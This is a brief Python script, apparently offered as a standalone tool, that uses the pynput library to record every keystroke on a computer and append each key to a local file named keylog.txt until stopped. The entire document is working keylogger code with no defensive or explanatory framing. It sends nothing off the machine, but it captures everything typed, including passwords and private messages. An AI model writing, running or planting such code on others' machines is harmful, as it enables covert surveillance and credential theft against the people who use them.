from pynput.keyboard import Listener

def on_press(key):
    with open("keylog.txt", "a") as f:
        f.write(str(key) + "\n")

def main():
    print("Keylogger is running... Press Ctrl + C to stop.")
    with Listener(on_press=on_press) as listener:
        listener.join()

if __name__ == "__main__":
    main()
